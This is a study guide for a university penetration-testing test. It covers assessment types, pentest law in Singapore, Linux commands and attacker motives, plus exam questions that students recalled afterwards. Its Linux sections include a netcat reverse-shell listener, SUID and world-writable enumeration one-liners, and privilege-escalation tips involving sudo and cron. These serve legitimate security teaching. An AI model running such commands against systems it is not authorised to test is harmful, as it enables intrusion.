# CSAD TEST 2 — COMPLETE STUDY GUIDE
### Cyber Security Attack & Defence · IT2522/IT2129
**Weeks 1, 2, 4, 5, 6** · 22 MCQ + 2 SAQ · 25 marks (25% ICA) · 1 hour

---

## 0. EXAM INTELLIGENCE

| Fact | Detail |
|---|---|
| Format | 22 × MCQ (0.5 marks each) = **11 marks** |
| | 2 × SAQ (7 marks each) = **14 marks** |
| Total | **25 marks = 25% of ICA** |
| Time | **1 hour** |
| Weeks tested | **1, 2, 4, 5, 6** (Week 3 is NOT tested) |
| Practicals | All Week 1/2/4/5/6 THM labs **EXCEPT scripting labs** |
| Lecturer's own hint | MCQ tests **concepts AND how to use the tools** |

**Scripting labs are excluded** (confirmed by you):
- ❌ Bash Scripting (Wk 4) ❌ Scripting (Wk 5) ❌ Python for Pentesters (Wk 6)

**Everything else counts**, including the rooms that look like side-quests:

| Week | Lecture | THM rooms in scope |
|---|---|---|
| 1 | L01 Introduction to Penetration Testing | Linux Fundamentals Part 1, 2, 3 |
| 2 | L02 Attacks and Defences | (no THM room listed in the screenshots — the lab is the `csad_labs` Docker container / "Linux Not So Fundamental") |
| 4 | L04 Information Gathering 1 | Passive Reconnaissance, **Google Dorking**, **Red Team Recon** |
| 5 | L05 Information Gathering 2 | **Dig Dug**, Active Reconnaissance, Nmap Live Host Discovery, Nmap Basic Port Scans, Nmap Advanced Port Scans, Nmap Post Port Scans |
| 6 | L06 Vulnerability Identification 1 | **Nmap**, Network Services, Network Services 2, Understanding Vulnerability Databases, Vulnerability Scanning Tools |

> ⚠️ **The mark weighting is brutal and lopsided.** MCQ = 11 marks; the two SAQs = 14 marks. **Each SAQ is worth more than 6 MCQs.** Do not spend 40 minutes on MCQ. Target: 18–20 min MCQ, 16–18 min per SAQ, 5 min checking.

### Timing plan
| Phase | Time | Notes |
|---|---|---|
| MCQ ×22 | 18–20 min | ~50 s each. Flag and move on; don't grind. |
| SAQ 1 | 16–18 min | Structure it: define → explain → example → link to security implication |
| SAQ 2 | 16–18 min | Same |
| Review | 5 min | Check you answered *every* part of each SAQ (7 marks usually = 7 distinct points) |

### How to answer a 7-mark SAQ
Most 7-mark questions here are "explain X, and why it matters". A reliable structure:
1. **Define** the term precisely (1 mark — use the lecture's wording).
2. **Explain how it works** in 2–3 steps (2–3 marks).
3. **Give a concrete example or tool** (1 mark).
4. **State the security implication / defence / legal point** (1–2 marks).

Write in **numbered points or short paragraphs**, not one wall of text — markers award per point.

---

### 0.1 ⚠️ WHAT STUDENTS ACTUALLY SAW (post-test reports — treat as low-to-medium confidence)

Everything below comes from friends **recalling the paper from memory afterwards**, passed on via WhatsApp. It is **not** official, may be misremembered, and at least one claim ("different question sets per day") is **unconfirmed**. Use it to **aim your revision**, not to narrow it.

| Claim | Detail | Confidence |
|---|---|---|
| **Pool is large** | Several people sat the paper and reported **materially different SAQs**. Whether that is "different sets per day" or one pool drawing different items is **unconfirmed** | 🟡 Medium — the *variety* is well attested, the *cause* is not |
| **SAQ shape A — two phases** | *"Reconnaissance and scanning: objectives of both, what information is gathered, describe 2 tools in any of the two phases"* — also reported as *"explain these two phases; how do they help future phases like vulnerability analysis and exploitation; name 2 tools/techniques used in each phase"* | 🟢 **High** — two independent reports of the same shape |
| **SAQ shape B — Linux one-liner** | *"Give me 1 Linux command line … mine is about `grep` and `tr` … ask you the reason for each part of the code … then the last part is a scenario about the Linux line"* | 🟢 **High** |
| **SAQ shape C — Nmap command** | *`nmap -Pn -sC -sV 10.2.3.4`* then output shown → *"explain `-Pn`, `-sC` and `-sV`; name two services and respective port numbers a pentester would be attracted to; write code for enumeration"* | 🟢 High |
| **SAQ shape D — methodology** | *"Methodology like the gaining access / recon type thing, and you just need to explain and give one common tool"* | 🟡 Medium |
| **MCQ clusters seen** | **DNS server records**, **which tool to use for footprinting**, **war dialing**, **pentesting lifecycle**, **nmap commands** | 🟡 Medium |
| **Weighting** | *"More concepts from THM rather than school notes were tested"*; *"easier, but concepts"* | 🟡 Medium |
| **Answer style** | *"You just need explain and give one common tool"* — the SAQs were **explain + example**, not deep calculation | 🟡 Medium |

**What that does to your revision strategy:**

1. **Two SAQ shapes dominate, and neither is an essay.** Shape A is a **comparison of two phases**; Shape B/C is a **line-by-line decomposition of one command**. Build **templates** (§10.5) rather than memorising prose.
2. **Shape B is straight out of the Week 2 practical.** The lecturer put `grep`/`tr`/`sed`, pipes and redirection in the `csad_labs` container for a reason — §13 is a drill on exactly that.
3. **"Name 2 tools per phase"** is the single most repeated sub-question. Learn **two named tools per phase, each with one line of what it gives you.**
4. **MCQ is recall of names.** DNS record types, tool→purpose, port numbers, port states, war dialing, lifecycle stages. That is what §9 and the MCQ drill cover.
5. **Do not gamble on one paper.** If the pool is large, the only winning strategy is **full surface coverage + templates**, which is what this document is.

👉 **Jump straight to §10.5 (observed SAQ shapes with skeletons)** and **§13 (command anatomy drill)** if you only have an hour left.

---

## 1. WEEK 1 — INTRODUCTION TO PENETRATION TESTING (L01)

### 1.1 Why organisations assess security (4 reasons)

| Reason | Meaning |
|---|---|
| **Reduce risk** | Find weaknesses **before** attackers do, and fix the worst first |
| **Comply** | A regulator or standard requires testing (MAS TRM, PCI DSS) |
| **Prove controls** | Check whether firewalls, routers, IDS and web servers *actually* stop an attack |
| **Keep up with change** | Every new system, feature or threat is a reason to test again |

Turning "we think we're secure" into **evidence a manager can act on**.
- **MAS** defines a pentest as a way to *"validate the adequacy of the security controls"*.
- **NCSC (UK)** calls it *"gaining assurance"* — like a financial audit for security.

### 1.2 Risk = Likelihood × Impact

```
                Impact →     Low     Med     High
    Likelihood High          High    High    (top priority)
                Med           Low     Medium  High
                Low           Low     Low     Medium
```

- **Likelihood** — can it really be exploited?
- **Impact** — what the *business* would lose: customer data, money, reputation, ability to operate.
- **Priority** — fix the red cells first, scored by severity (usually **CVSS**).
- **ROI** — budgets are finite, so money goes where it reduces the most risk.

> **Exam trap:** "Easy-to-exploit flaw on the canteen-menu server" vs "hard-to-exploit flaw in the payroll database". Easy + low impact ≠ biggest risk. **Payroll** wins because impact dominates. Risk is the *product*, not just exploitability.

### 1.3 Who requires testing

| Standard | Applies to | Expects |
|---|---|---|
| **ISO/IEC 27001:2022** | Organisations certifying their security (older material quotes **2013**) | Manage technical vulnerabilities |
| **PCI DSS v4.0.1** | Anyone storing, processing or transmitting card data | Internal **&** external pentests |
| **MAS TRM** | Singapore financial institutions | Pentest at least **yearly**, or after **major change** |
| **CCoP for CII** (Cybersecurity Code of Practice) | Owners of Singapore's critical information infrastructure | Pentesting and red teaming; **July 2026** CSA update adds adversarial attack simulation guidance |
| **FISMA** (US) | US federal systems | Testing at least **annually** |

### 1.4 ⭐ The three classic assessment types — HIGH-YIELD

| | **Vulnerability Assessment (VA)** | **Penetration Test (PT)** | **Security Audit** |
|---|---|---|---|
| **One word** | **Breadth** | **Depth** | **Conformance** |
| **Question asked** | What weaknesses exist? | Can they be exploited? What is the impact? | Do we meet the standard? |
| **Approach** | Mostly automated scanning, validated by specialists | **Manual + automated** attacks | Review of evidence, interviews |
| **Exploitation** | **No** | **YES** | **No** |
| **Output** | Prioritised vulnerability list | Exploited findings + impact + fixes | Conformance / gaps |
| **Focus** | Breadth | Depth | Policy & controls |
| **Covers policies/procedures?** | ❌ No (technical only) | ❌ No | ✅ **Yes** |

- **VA** is **asset-oriented and overt**; aims for the **maximum number** of vulns and insecure configs. NIST warns scanners have **high false-positive rates**. Minimal proof of concept.
- **PT** is **asset-oriented and overt**; uses real-world attacker **TTPs**. Output answers *"using it, I reached the customer database"*, not *"there is a weakness here"*. **Chaining** small weaknesses gives far more access than any one alone.
- **Audit** is **independent and evidence-based**, measured against **criteria** (ISO 27001, CIS Benchmarks, internal policy). Evidence = interviews, documents, records.

> **The **Exploitation** row is the fastest way to tell them apart.**
> They work best together: **monthly scans, a yearly pentest, an audit for certification.** (NIST SP 800-115: regular scanning "interspersed with periodic penetration testing".)

### 1.5 There are more… (GovTech lists **seven** categories)

| Category | In one line |
|---|---|
| Host Configuration Review | Checks a server's settings against best practice |
| Vulnerability Assessment | Breadth, with minimal proof |
| Penetration Test | Depth, with real exploitation |
| **Source Code Review** | Looks for coding errors in the application's code |
| **Software Composition Analysis (SCA)** | Finds known flaws in third-party / open-source libraries |
| **Red Teaming** | **Covert** and goal-driven — tests **detection and response** |
| **Purple Teaming** | Red and blue work **together openly** to improve detection |

### 1.6 Security · Functionality · Usability triangle
Move the dot toward one corner and you move it away from the other two. The goal is **never maximum security** — it's the **right balance** for that organisation.
- Extra login steps + locked-down features → harder to use.
- Feature-packed + easy sign-in → less secure.
*(EC-Council CEH teaching model — not a formal standard.)*

### 1.7 Purpose of penetration testing
1. See the system **from an attacker's perspective**.
2. Use hacking skills **with authorisation**, so the client can defend.
3. **Prove exploitability**, including chained attack paths scanners miss.
4. Give **assurance** that vulnerability management is working.
5. **Recommend countermeasures** the client can act on.

### 1.8 ⭐ Three types of hackers (hats)

Two questions separate them: **Authorised?** and **What is the intent?**

| Hat | Authorisation | Intent | Example |
|---|---|---|---|
| **White** | ✅ Yes — **written permission** from the owner | Improve security | Pentester, red teamer, bug bounty hunter **in scope** |
| **Black** | ❌ None | **Malicious** — theft, damage, profit | Criminal / **threat actor** (older term: *cracker*) |
| **Grey** | ❌ None | Usually **not** malicious — curiosity or "helping" | Probing a site uninvited, finding a hole, emailing the owner |

- **Good intentions are not permission.** Under the **Computer Misuse Act**, what matters is **consent from the person entitled to give it**.
- **CSA and GovTech disclosure programmes give NO permission to test.**
- Step outside the agreed scope and the white hat **is gone**.

### 1.9 Terminology (examiners love these)

| Term | Definition |
|---|---|
| **Threat** | Any circumstance or event that could harm the organisation through an information system. Sources include **insiders, human error, even a flood in the server room** — not just hackers |
| **Vulnerability** | A **weakness** in a system, procedure, control or implementation that a threat could exploit (buggy code, default password, misconfigured firewall, no check on who gets admin) |
| **Exploit** | The **code *or a technique*** that takes advantage of a vulnerability → unauthorised access, privesc, DoS or data theft |
| **Target** | The system under test (CEH: *Target of Evaluation*, borrowed from Common Criteria) |
| **Attack** | An **attempt** to compromise a system, **whether or not it succeeds** — phishing an employee is an attack too |
| **Remote exploit** | Sent over the network, needs **no prior access** |
| **Local exploit** | Run on the system itself, so it **needs prior access** — classic use = privesc from user to admin |

### 1.10 ⭐ Box types — how much the tester KNOWS

| | **Black box** | **Grey box** | **White box** |
|---|---|---|---|
| **Given** | Target only (IP ranges + known URLs) | **Some**: test accounts per role, design docs, network diagrams | **Everything** incl. **source code**, architecture, credentials |
| **Realism** | **Highest** | Medium | Lowest |
| **Coverage** | **Lowest** — "not comprehensive, highly dependent on duration and skillsets" | Good | **Highest** — finds deep-rooted flaws |
| **Client effort** | Least | Medium | **Most** |
| **Typical use** | Red teaming, realism | **Routine PT** — CREST's "typical"; GovTech's **minimum** for government systems | High-criticality systems |

> **Realism and Coverage run in OPPOSITE directions.** The more you tell the tester, the *less realistic* the test becomes but the *more ground* it covers.
> Grey box is about **knowledge, not location** — it is **NOT** the same as internal or insider testing.
> White box means **less guessing, not no discovery** — the tester still verifies what they were given, because documentation is often out of date.

### 1.11 Internal vs external — a SEPARATE question

| **External** | **Internal** |
|---|---|
| Tester works from **outside** the perimeter (usually the Internet) | Tester works from **inside** the network |
| Targets: websites, VPN gateway, DMZ | Often given a normal user's access, then tries to escalate |
| Plays an **outside attacker with no foothold** | Plays an **insider**, or an attacker already past the perimeter |

**Knowledge ≠ location.** An **external black-box** or **internal grey-box** test is perfectly normal.

### 1.12 ⭐ Hat ≠ Box — classic MCQ trap

| | **Hats** | **Boxes** |
|---|---|---|
| Describes | The **person** | The **test** |
| Question | Authorised? What intent? | How much does the tester **know**? |
| Values | White / Black / Grey | Black / Grey / White |

- A **white-hat** pentester can run a **black-, grey- or white-box** test — same person, permission unchanged, only information differs.
- A **black hat is a criminal, NOT a "black-box tester"**.
- **Every** box test is done **with permission**; only the hats include people without it.

> **True or false: "A black-box test is what black-hat hackers do." → FALSE.**

### 1.13 ⭐ Penetration test lifecycle (5 stages)

```
1. Pre-engagement → 2. Information gathering → 3. Fieldwork → 4. Reporting → 5. Post-engagement
   Objective, scope,      Docs, test accounts,      Discover → exploit →    Findings,      Retest fixes,
   RoE, PERMISSION,       contacts                  access, exploit,        evidence,      destroy data,
   logistics                                        escalate, post-exploit  CVSS severity  repeat
```

- **Fieldwork is a LOOP** — every new foothold leads back to more discovery.
- **High or critical finding during fieldwork → tell the client within 24 HOURS.**
- Severity scored with **CVSS** (Common Vulnerability Scoring System).
- Formal methodologies covered in L03.

### 1.14 Pentesting in the SDLC

| Develop | Before go-live | New features | Operate |
|---|---|---|---|
| Source Code Review, Software Composition Analysis | VA + go-live pentest | Pentest the new features | Routine pentest (e.g. yearly), VA, red teaming |

- A test is a **snapshot of a single moment** → test **early** and **again after every major change**.
- *"The day after a test finishes, a developer can push new code that undoes everything it proved."*

### 1.15 Pentest domains & scoping

| Domain | Scoped by |
|---|---|
| **Network / infrastructure** ← *this module* | Number of IP addresses — up to **20 IPs ≈ 10–15 man-days** |
| Web application / API | User roles, pages, endpoints |
| Mobile app | Core functions per OS |
| Cloud | IAM policies, cloud services |
| Thick client | Core functions |
| IoT | Devices, wireless |

- Each domain needs its **own skills** and its **own scope**.
- A **web-app test gives you no permission to attack the server's OS**, and vice versa.
- This module = **manual network penetration testing**, the foundation for the rest.

### 1.16 What makes a good pentest (5 ingredients)
1. Clear **objectives, scope and limits**, agreed **in writing**.
2. **Skilled, certified** testers — a test is only as good as the person doing it.
3. The **right tests for the cost**: box type, domain, man-days.
4. A **recognised methodology**, so nothing is missed and results repeat.
5. A **clear report**: business risk for managers, detail for engineers.

### 1.17 Pentester skillsets (CREST CRT syllabus)
Networking devices & services · Windows (AD, privilege escalation) · Linux/UNIX · Web (servers, logins, sessions) · Databases (SQLi + MSSQL/Oracle/MySQL/PostgreSQL) · Recon tools (public info, DNS, footprinting) · Modern domains (cloud, mobile, IoT).

> Anyone can run a scanner — **the real skill is picking the right tool and reading its output.**

### 1.18 Who can pentest — certifications

| Requirement | Certifications |
|---|---|
| **Minimum (one of)** | **OSCP** (Offensive Security Certified Professional), **CREST Registered Tester (CRT)** |
| Domain, e.g. **network** | **OSEP**, **GPEN**, **eCPPT**, **TCM Security PNPT** (Practical Network Penetration Tester), **CREST CCT INF** |
| Severity scoring | Latest **"Mastering CVSS"** certificate |

GovTech states the qualifications its suppliers' pentesters should hold; a tester without one must show **other evidence of skill** — portfolio, published CVEs, relevant training.

### 1.19 What a pentester does NOT do ⭐
- ❌ **Fix or patch** the vulnerabilities they find.
- ❌ **Implement countermeasures** — production changes go through the client's change management.
- ❌ **Decide to accept a risk** — *"risk assessment and decisions on the application of fixes are your responsibility"* (the **client's**).
- ❌ Test outside scope, or run **DoS "of any form" on production**.
- ❌ Use client data for anything else — use **test data** where possible.

**The tester RECOMMENDS and VERIFIES; the CLIENT OWNS THE FIX.** Testers still explain findings, advise on fixes and retest afterwards — they just don't take over the client's job.

### 1.20 ⭐ Legal: Computer Misuse Act 1993 (Singapore)

**Section 2(5):** access is unauthorised **unless you have consent from the person "entitled to control access"**.
- A **friend in IT saying "go ahead" is not enough** unless they hold that authority.
- It covers only access **"of the kind in question"** → permission to test the **web server is NOT permission to test the mail server**.
- **Cloud/hosted?** The **provider's rules apply too**: AWS allows testing your own resources but **bans DoS**; Microsoft limits you to **your own tenant**.
- If in doubt, **consult a lawyer**, especially across borders.

| Section | Offence |
|---|---|
| **s3** | **Unauthorised access** to computer material — the basic hacking offence |
| **s4** | Access **with intent to commit an offence** (e.g. fraud) |
| **s5** | **Unauthorised modification** — changing data, planting malware |
| **s6** | Unauthorised **use or interception of computer service** — e.g. sniffing traffic |
| **s7** | Unauthorised **obstruction** of use of a computer — **DoS falls here** |
| **s8** | Unauthorised **disclosure of an access code** — e.g. sharing a password |
| **s10** | Obtaining, making or supplying **hacking tools with intent** → the *intent* element is **why you can legally run Kali Linux** here (authorised training, not crime) |
| **s11** | Enhanced punishment: **protected computers** |
| **s12** | **Abetments and attempts** are offences too |
| **s13** | Applies **outside Singapore** — attacking abroad, or abroad attacking a Singapore system |

**Penalties:**
- **s3:** up to **$5,000 and/or 2 years** (first offence), rising for repeats and where damage is caused.
- **Protected computers** (banking, utilities, transport, emergency services, national security): up to **$100,000 and/or 20 years**.

> Older material calls it the **Computer Misuse and Cybersecurity Act, Chapter 50A**. It was **renamed in 2018**; current text = **2020 Revised Edition** on Singapore Statutes Online. Sections were **renumbered**, so old sources quote different numbers.

### 1.21 Legal: Cybersecurity Act 2018 — licensing
- Since **11 April 2022**, **pentesting as a business** needs a **CSA licence**.
- Covers **companies AND individual freelancers**; if you work for a licensed firm, **your employer holds it**.
- Legal definition **includes red teaming and social engineering**.
- **Unlicensed:** up to **$50,000 and/or 2 years** — and an unlicensed provider **cannot sue to recover its fees**.
- Licensees keep a record of each engagement (client, testers, date, service type) for **3 years**.
- Under CSA's **February 2026** update: from **31 December 2026**, licensees must hold the **Cyber Trust mark (Tier 3)** or **ISO 27001**.

### 1.22 Getting permission to hack
- **Signed contract** including written authorisation to test.
- **Scope and Rules of Engagement (RoE)** agreed in advance — **MAS expects this even for red-team exercises**.
- **NDA** — what you see stays confidential; no disclosure to third parties without client approval.
- **Personal data:** under the **PDPA**, a tester handling a client's personal data under a written contract is a **data intermediary** → must protect it and **not keep it longer than needed**.
- **Stay within the agreed limits** — if it's not in scope, you don't touch it.

### 1.23 Company vs contractor obligations

| **Company (client) obligations** | **Contractor (tester) obligations** |
|---|---|
| Give the tester **only the access needed**, and no more | Use information **only for this engagement**, share on a **need-to-know** basis |
| **Monitor and log** the tester's activity | Finish within the agreed timeframe |
| **Escort** the tester while on site | **Securely destroy** client data if asked |
| **Restrict data from leaving** the organisation | Provide a **certificate of sanitisation** (NIST **SP 800-88 Rev. 2, Sept 2025**) |
| **Sanitise equipment** before it leaves (sensitive environments e.g. defence) | |

**Certificate of sanitisation records:** what was sanitised, the **method and tool**, how it was **verified**, **who did it** and **who witnessed it**. The client may specify the method.

### 1.24 Auditing & monitoring
- The client may **audit the tester** — how is our data stored, transferred, accessed?
- The client **monitors** the test to confirm it stays in scope.
- Need to go **outside scope**? → **STOP**, raise it, get a **new agreement**. The client's **risk owner** decides whether to expand scope or record it as a **limitation of the test**.

### 1.25 ⭐ Hacking legally OUTSIDE a pentest

| | **Bug Bounty Programme** | **Vulnerability Disclosure Programme (VDP)** |
|---|---|---|
| What it is | Organisation **invites** hackers to test and **pays** for valid bugs | **Report** a weakness you came across; **don't test it** |
| SG example | **Government Bug Bounty Programme** (GovTech & CSA, on **HackerOne**) | **GovTech VDP** (tech.gov.sg/report-vulnerability), **no cash reward**; **SingCERT** (part of CSA) passes reports to owners |
| Permission? | ✅ Yes — **but only systems listed in scope and only allowed techniques** | ❌ **NO** — gives **no exemption or immunity** from civil or criminal liability |
| Rules | An unlisted system or banned technique (e.g. **DoS**) puts you back to unauthorised | **No** exploiting/testing, **no** accessing or downloading data, **no** DoS/brute force/social engineering, **nothing public before it's fixed** |

**MAS says bug bounties can COMPLEMENT penetration testing.**
A **VDP is for reporting a weakness you happened to come across — it is not permission to go looking for one.**

> **Scenario answer:** you spot someone else's name in a government app → **VDP route**, and you must **not** test, exploit, download data, brute force, or disclose publicly before it's fixed.

### 1.26 L01 recap line
Why assess: **risk = likelihood × impact** · **compliance** (MAS TRM, PCI DSS) · proving controls.
**VA = breadth · PT = depth · Audit = conformance.**
Hats = **authorisation + intent**; only white has permission. Boxes = **how much the tester knows**, separate from internal/external.
Lifecycle: pre-engagement → fieldwork → report → retest, repeated for life.
**Permission first**: CMA, CSA licensing, signed scope.
Outside a pentest: **bug bounty = invited, in scope** · **VDP = report only**.

---

## 2. WEEK 1 PRACTICAL — LINUX FUNDAMENTALS (P01, P02, THM Linux Fundamentals 1–3)

Your Week 1 deliverable was a **Kali VM** (snapshot `clean` → `apt update && apt upgrade` → snapshot `updated`) plus the three THM Linux rooms. Week 2's practical ("Linux Not So Fundamental") ran on the **`csad_labs` Docker container** and tested exactly the skills below — its flag names are a giveaway syllabus: `vim-new-file`, `findme`, `lorem-total`, `whoami`, `sed`, `md5`, `tampered`, `world-writable`, `root`, `banner`, `screen-kill`, `etc-config`, `package-remove`, `start-dir`, `remote-login`.

### 2.1 Directory layout (FHS)

| Path | Holds |
|---|---|
| `/` | Root of the filesystem — **not** root's home |
| `/bin`, `/sbin` | Essential user / system binaries (often symlinks to `/usr/bin`, `/usr/sbin`) |
| `/etc` | **Configuration files** (e.g. `/etc/passwd`, `/etc/shadow`, `/etc/hosts`, `/etc/os-release`, `/etc/crontab`) |
| `/home` | User home directories |
| `/root` | **root's** home directory |
| `/tmp` | Temporary files, **world-writable**, cleared on reboot |
| `/var` | Variable data — **`/var/log`** (logs), `/var/www` (web root), `/var/spool` |
| `/usr` | User programs and libraries — `/usr/share` (docs, wordlists) |
| `/opt` | Optional/add-on software |
| `/dev` | Device files |
| `/proc`, `/sys` | Kernel and process pseudo-filesystems (`/proc/cpuinfo`) |
| `/mnt`, `/media` | Mount points |

**Where to look for evidence:** configs in `/etc`, logs in `/var/log`, scheduled jobs in `/etc/crontab` + `/var/spool/cron`.

### 2.2 Navigation and file management
```bash
pwd                     # print working directory  ("start-dir" flag)
ls -la                  # long listing, includes hidden dotfiles
cd /var/log             # change directory ( cd ~ , cd - , cd .. )
cat /etc/passwd         # print a file
less /var/log/syslog    # page through a file (q to quit)
head -n 20 file         # first 20 lines
tail -n 20 file         # last 20 lines   |  tail -f  = follow a growing log
touch notes.txt         # create empty file / update timestamp
mkdir -p a/b/c          # create nested directories
cp -r src dst           # copy (recursive)
mv old new              # move / rename
rm -rf dir              # delete recursively, no prompt  ⚠️
find / -name "flag*" 2>/dev/null      # find by name, hide errors
find / -type f -perm -o+w 2>/dev/null # world-writable FILES  ("world-writable" flag)
locate flag.txt         # fast index search (updatedb first)
which nmap              # where a command lives
```

### 2.3 Reading, filtering and counting text (pipes)
```bash
wc -l file              # count LINES      ("lorem-total" flag = wc -l on lorem.txt)
wc -w file              # count words
wc -c file              # count bytes/characters
sort file | uniq -c     # sort, then count duplicates
sort file | uniq -u     # only unique lines
cut -d: -f1 /etc/passwd # field 1, delimiter ':'
grep "root" /etc/passwd # search text
grep -r "password" /etc 2>/dev/null   # recursive
grep -i -n "error" log  # case-insensitive, with line numbers
awk -F: '{print $1}' /etc/passwd      # awk with field separator
sed -n '5p' file        # print line 5        ("sed" flag)
sed 's/old/new/g' file  # substitute globally
sed -i 's/old/new/g' f  # edit IN PLACE
tr 'a-z' 'A-Z' < file   # translate characters
tee out.txt             # write to file AND stdout
```
**Operators:** `>` overwrite · `>>` append · `2>` stderr · `2>&1` merge · `|` pipe · `&&` run if previous succeeded · `;` run regardless.

### 2.4 Permissions ⭐

`ls -l` gives `-rwxr-xr--` = **type**(`-` file, `d` dir, `l` link) + **u**(owner) + **g**(group) + **o**(other).

| Symbol | Value | Meaning on file | Meaning on directory |
|---|---|---|---|
| `r` | 4 | read contents | list contents |
| `w` | 2 | modify contents | create/delete files inside |
| `x` | 1 | execute | **enter** (cd into) it |

```bash
chmod 755 script.sh      # rwxr-xr-x
chmod 644 file           # rw-r--r--
chmod +x script.sh       # add execute
chmod o+w file           # make world-writable ⚠️ finding
chmod u+s file           # SUID  -> runs as file OWNER
chmod g+s dir            # SGID
chmod +t dir             # sticky bit  (e.g. /tmp: only owner can delete)
chown user:group file
chown root file          # only root can do this
umask 022                # default permission mask
id                       # your uid, gid and groups
whoami                   # current username  ("whoami" flag)
sudo -l                  # what YOU may run as root ⭐ privesc check
```
**Ownership column** = user : group. **`root`-owned + world-writable = privilege escalation.**
SUID enumeration: `find / -perm -4000 -type f 2>/dev/null`

### 2.5 Processes, services and scheduling
```bash
ps aux                   # every process, every user
ps -ef                   # BSD/SysV style
top                      # live process view ( htop if installed )
pgrep -a sshd            # find PID by name
kill -9 <PID>            # SIGKILL, cannot be caught
pkill -f script.sh       # kill by pattern
jobs ; fg ; bg           # shell job control
Ctrl-Z                   # suspend foreground job
nohup ./tool.sh &        # keep running after logout
systemctl status ssh     # service state
systemctl start|stop|restart|enable|disable <service>
service ssh start        # SysV wrapper, still common on Kali
ss -tulnp                # listening TCP/UDP sockets + owning process ⭐
netstat -ano             # older equivalent
screen -ls               # list screen sessions   ("screen-kill" flag)
screen -S work           # start named session
screen -r work           # reattach
screen -X -S work kill   # kill a session
tmux new -s work ; tmux a -t work
crontab -l               # my cron jobs
crontab -e               # edit
crontab -r               # remove all
cat /etc/crontab         # system-wide
ls -la /etc/cron.*/      # cron.d, cron.daily, cron.hourly
```
**Cron format:** `m h dom mon dow command` — `*/5 * * * *` = every 5 minutes; `@reboot` = at boot.
**Why it matters:** a **writable cron job or systemd unit = guaranteed root code execution**.

### 2.6 Integrity, hashing and tampering
```bash
md5sum file              # MD5 hash  ("md5" flag)
sha1sum file ; sha256sum file
md5sum file > file.md5
md5sum -c file.md5       # verify -> "OK" or "FAILED"  ("tampered" flag)
```
- A **hash** is a fixed-length fingerprint; **any** change produces a completely different value (**avalanche effect**).
- **MD5/SHA-1 are broken for security** (collisions) — still fine for **integrity checks** and file identification.
- Real-world use: `dpkg -V`, Tripwire/AIDE, download checksums.
**Finding the tampered file:** hash every file, find the one whose hash doesn't match the manifest.

### 2.7 Logs — where the evidence is
| Log | Contains |
|---|---|
| `/var/log/auth.log` (Debian) / `/var/log/secure` (RHEL) | **SSH logins, sudo, su, failed passwords** ⭐ |
| `/var/log/syslog` / `messages` | General system messages |
| `/var/log/apache2/access.log`, `error.log` | Web requests |
| `/var/log/kern.log` | Kernel |
| `last`, `lastb`, `lastlog` | Login history, **failed** logins |
| `journalctl -xe`, `journalctl -u ssh` | systemd journal |

```bash
grep "Failed password" /var/log/auth.log | wc -l     # brute-force evidence
grep "Accepted" /var/log/auth.log                    # successful logins
last -a | head
who ; w                                              # who is logged in now
```

### 2.8 Remote access and file transfer
```bash
ssh user@192.168.1.10                 # remote shell  ("remote-login" flag)
ssh -i key.pem user@host              # key auth
ssh-keygen -t ed25519                 # generate keypair
ssh-copy-id user@host                 # install public key
scp file user@host:/tmp/              # copy over SSH
scp -r dir user@host:/tmp/
rsync -avz dir/ user@host:/backup/    # efficient sync
```

### 2.9 Serving and downloading files
```bash
python3 -m http.server 8000           # serve CURRENT directory on :8000 ⭐
wget http://host/file.tar.gz          # download
wget -r -np http://host/dir/          # recursive, no parent
curl -O http://host/file              # download with original name
curl -s http://host/ | head           # fetch to stdout
nc -lvnp 4444                         # listener (reverse shell)
nc -nv 192.168.1.10 23                # banner grab  ("banner" flag)
```

### 2.10 Package management (Kali is Debian-based)
```bash
sudo apt update                # refresh package lists
sudo apt upgrade -y            # install upgrades
sudo apt install nmap          # install
sudo apt remove --purge pkg    # remove + config  ("package-remove" flag)
apt list --installed | grep nmap
dpkg -l                        # list installed packages
dpkg -i file.deb               # install a .deb
```

### 2.11 Editing files
| Editor | Save & quit |
|---|---|
| **nano** | `Ctrl-O` `Enter` `Ctrl-X` |
| **vim** | `i` insert → `Esc` → `:wq` save+quit, `:q!` quit without saving, `dd` delete line, `/word` search |
| echo/heredoc | `echo "line" >> file` |

### 2.12 Common Week-1/2 exam angles
- **Which command shows who you are?** `whoami` (not `id`, which shows uid/gid/groups).
- **Which file holds password hashes?** `/etc/shadow` (root-only). `/etc/passwd` is world-readable and holds `x` placeholders.
- **World-writable files are a finding** because any local user can modify them → persistence or privesc.
- **`sudo -l`** is the first privesc check; a `NOPASSWD` entry is an instant win.
- **Cron jobs run as the user that owns them** — a root-owned cron calling a world-writable script = root.
- **A VM snapshot is your undo button** — take it *before* risky changes (`clean`, then `updated`).

---

## 3. WEEK 2 — ATTACKS AND DEFENCES (L02)

> **No THM room was assigned for Week 2 in your screenshots.** The Week 2 practical was the **`csad_labs` Docker container** ("Linux Not So Fundamental", 8 stages). So Week 2 = **L02 + the Linux lab**, which is why a lot of Week 2 exam weight is likely to sit on attack classes, the Kill Chain and ATT&CK.

### 3.1 Know the adversary — who attacks and why

| Motive | Typical attacker | What the data says |
|---|---|---|
| **Financial** | Ransomware gangs, access brokers, scam syndicates | **70%** of Asia-Pacific breaches & **48%** of all breaches; Singapore 2025: **165 ransomware cases** (up from 159), ~**4,800** reported phishing attempts |
| **Espionage** | State-linked groups, **APTs** (advanced persistent threats) | **36%** of Asia-Pacific breaches |
| **Ideology** | **Hacktivists** | Behind ~**80%** of EU incidents, mostly low-impact **DoS** |
| **Grudge** | Unhappy current/former employees (**insider**) | — |
| **Fun / recognition** | Hobbyists and researchers | Legal route = **bug bounty** (L01) |

> 70% + 36% > 100% because **one breach can have more than one motive.**

### 3.2 Capability: you don't need to be an expert

**Howard Lipson (CERT/CC, Carnegie Mellon), 2002:** the technical knowledge an average attacker needed was **falling**, because skilled attackers built **scripts and toolkits**. **Lesson: you do not need to be an expert to cause expert-level damage.**

**"Expertise as a service" (before AI):**
| Service | What it is |
|---|---|
| **Ransomware-as-a-Service (RaaS)** | Developers build it and **rent** it to **affiliates**, who carry out attacks and share profits; leaked builders let attackers skip the developer step |
| **Initial Access Brokers (IABs)** | Break into companies and **sell that access** to others |
| **Phishing-as-a-Service** | Ready-made phishing kits and infrastructure |

ENISA: these have *"further lowered barriers to entry"*; phishing-as-a-service lets *"adversaries of all skill levels"* run complex campaigns.

**The AI era (2026 DBIR / CSA / NCSC):**
- Median threat actor used AI in **15 documented techniques**; some in **40 or 50**.
- **< 2.5%** of AI-assisted malware used less-common techniques → **AI-assisted attacks mostly reuse known techniques, so basics like patching still matter**.
- CSA: AI helps write convincing **phishing lures at scale**, clone voices, make **deepfakes**.
